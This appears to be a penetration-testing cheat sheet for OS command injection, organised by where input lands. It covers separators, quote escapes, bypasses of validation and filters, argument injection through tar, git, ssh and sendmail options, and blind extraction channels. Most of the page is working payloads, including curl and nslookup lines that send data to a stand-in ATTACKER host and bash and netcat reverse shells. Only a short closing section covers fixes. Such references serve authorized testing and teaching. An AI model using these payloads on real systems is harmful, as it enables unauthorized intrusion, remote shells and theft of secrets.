---
title: Command injection — Reference
brand: Command <span>injection</span>
tagline: Command injection reference · by where your text lands
sub: Somewhere a program builds a command line with your words in it
---
A practical reference for finding and exploiting **OS command injection**. It is organised by
where your text lands in the command and by what comes back. Use only on systems you are
authorized to test. Examples are for a Unix shell (`/bin/sh`).

# Workflow

```
1. Where could a system command be? Anything that pings, resolves, converts, compresses,
   backs up, sends mail, makes a PDF or a thumbnail, runs a "diagnostic".
2. Does a separator work? Try them all, and look at output, errors and time.
3. Nothing? You may be inside quotes, or behind a validation: see below.
4. It runs but shows nothing: pick a channel. Status, time, a file, the network.
5. Filtered: find out exactly what is refused, one character and one word at a time.
6. No shell at all (arguments only): attack the program, not the shell.
```

# Where to look {#where-to-look}

```
host=  ip=  domain=  url=  file=  path=  name=  email=  to=  format=  size=  lang=  cmd=  exec=
```

Every parameter, including the ones the form does not send: hidden fields, fields commented
out in the HTML, parameters named in the JavaScript, names from a wordlist
(`ffuf -w burp-parameter-names.txt -u 'URL?FUZZ=;sleep+5' -mt '>4000'`), headers
(`User-Agent`, `X-Forwarded-For`) that end up in a log-processing command, file names of
uploads.

# Separators {#separators}

```
;  id            runs after, whatever happens
&& id            runs if the first command worked
|| id            runs if the first command failed
|  id            the first command's output goes to id (and is lost)
&  id            the first command goes to the background
%0a id           a new line
$(id)  `id`      runs first, its output is pasted into the original command
```

A probe that shows itself whatever the context:

```
;id;    |id    $(id)    `id`    %0aid    ';id;'    ";id;"    ;sleep 5;    $(sleep 5)
```

URL-encode `&` (`%26`), `;` (`%3b`), `+` and spaces when you send them by hand.

# Inside quotes {#inside-quotes}

| Your text is in | A separator is | Get out with |
|---|---|---|
| `"..."` | just a character | `"; id; "`  ·  `$(id)` and `` `id` `` run without getting out |
| `'...'` | just a character, and so is `$( )` | `'; id; '` |
| nothing | a separator | `; id` |

Something after your text gets in the way? Comment it out (`; id #`), or give it somewhere to
go (`; id; echo `). When output is in-band but the substitution's output is swallowed, send it
to the error stream: `$(id >&2)`.

# It is validated {#it-is-validated}

| The check | What gets through |
|---|---|
| "contains an IP address / an email / a number" (a regular expression with no `^` and `$`) | `127.0.0.1; id` |
| Anchored with `^...$` in Ruby, or with the multiline flag anywhere | the anchors match one line, not the whole text: `127.0.0.1%0aid` |
| Anchored with `^...$` in PHP or Python | only one final newline gets through (`127.0.0.1%0a`): look elsewhere |
| "starts with http://" | `http://x; id`, `http://x$(id)` |
| A length limit | short commands, `$(sh<f)`, staging the payload in a file first |
| An allow list of values for one field | the other fields |

# No output {#no-output}

The command runs and you see nothing. Prove it first, then choose a channel.

```
; sleep 5                                             does the answer take five seconds longer?
```

| Channel | When | How |
|---|---|---|
| Exit status | the page says yes/no, ok/failed | `; grep -q '^FLAG{a' secret.txt` and read yes or no |
| Time | the request waits for the command | `; grep -q '^root' /etc/passwd && sleep 3` |
| A file | some folder is served by the web server | `; id > /var/www/html/out.txt`, then fetch it |
| The network | the server can make requests | `; curl "http://ATTACKER/?d=$(id \| base64 -w0)"` |
| DNS | only DNS gets out | `; nslookup $(whoami).ATTACKER` |

One character at a time through a yes/no channel:

```
k='FLAG{cmdi_'
while [ "${k%\}}" = "$k" ]; do
  for c in 0 1 2 3 4 5 6 7 8 9 a b c d e f '}'; do
    curl -s "$B/api/blind" --data-urlencode "name=localhost; grep -q '^$k$c' secret.txt" | grep -q Yes && { k="$k$c"; break; }
  done; echo "$k"
done
```

Out of band, with nothing but the request the tool already makes:

```
http://ATTACKER/hook?d=$(base64 -w0 secret.txt)
```

Encode what you send (`base64 -w0`): files have characters that break a URL. If the command is
sent to the background (no delay), time is useless: use a file or the network.

# There is a filter {#there-is-a-filter}

Find out what is refused first: one character, one word at a time.

| Refused | Use instead |
|---|---|
| Spaces | `${IFS}`  ·  `$IFS$9`  ·  a tab (`%09`)  ·  `<` (`cat<file`)  ·  `{cat,file}` (bash only) |
| `;` `&` `\|` | a newline (`%0a`)  ·  `$( )`  ·  backticks |
| `$( )` and backticks | a separator, then the command |
| A word (`cat`, `passwd`) | `c\at`  ·  `c''at`  ·  `c"a"t`  ·  `/bin/c?t`  ·  `$(printf 'c\141t')` |
| A file name | wildcards: `s?cret.txt`, `s*`, `/e??/p*d` |
| `cat` itself | `tac`, `nl`, `sort`, `rev \| rev`, `while read l; do echo $l; done < file`, `grep . file` |
| `/` | `${HOME:0:1}` (bash), `$(printf '\57')`, `cd ..` step by step |
| Everything but a few characters | build it elsewhere: write a script in pieces, then run it |

```
;c\at${IFS}s?cret.txt          no spaces, no "cat", no "secret"
x%0acat secret.txt             no ; | & $ ( )
```

Remember which shell you are in: `/bin/sh` on Debian and Ubuntu is dash, where `{a,b}`,
`$'...'`, `<<<` and `${x:0:1}` do not exist.

# Only the arguments {#only-the-arguments}

When the program is started directly, with your text as one argument, there is no shell to
talk to. But an argument that begins with a dash is an option, and many programs have options
that run things or write files.

| Program | Option |
|---|---|
| `tar` | `--checkpoint=1 --checkpoint-action=exec=CMD`  ·  `--use-compress-program=CMD`  ·  `-I CMD` |
| `curl` | `-o /path/file` (write anywhere)  ·  `-K file` (read options)  ·  `-T file URL` (send a file) |
| `wget` | `-O /path/file`  ·  `--post-file=file`  ·  `--use-askpass=CMD` |
| `find` | `-exec CMD ;`  ·  `-fprintf file ...` |
| `zip` | `-TT CMD` with `-T` |
| `git` | `--upload-pack=CMD`  ·  `-c core.sshCommand=CMD`  ·  `--output=file` |
| `ssh` | `-oProxyCommand=CMD` |
| `sendmail`, PHP `mail()` | `-OQueueDirectory=/tmp -X/var/www/html/shell.php` |
| `rsync` | `-e CMD` |

```
notes,--checkpoint=1,--checkpoint-action=exec=cat /path/secret.txt
```

GTFOBins lists the options of every common program. If you control the start of the argument
you can inject an option; if a `--` comes before your text, you cannot.

# From a command to a shell

```
bash -c 'bash -i >& /dev/tcp/ATTACKER/443 0>&1'
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc ATTACKER 443 > /tmp/f
echo BASE64 | base64 -d | sh                      when quotes and symbols are a problem
```

# Automation

```
commix --url="http://TARGET/api/check" --data="url=x" --os-shell
```

commix finds in-band, time-based and file-based injections by itself. Know how to do it by
hand first: it is slow, loud, and gives up on filters a person gets past in a minute.

# Reporting and fixing

- Show one harmless command (`id`), the parameter and the request.
- Do not build command lines. Start the program directly with a list of arguments, validate
  each value against what it should be (anchored), and put `--` before values so that they
  cannot be options.
- Where a shell is unavoidable, escape every value (`escapeshellarg`), never a block list.
- Run the service as a user that can do very little.
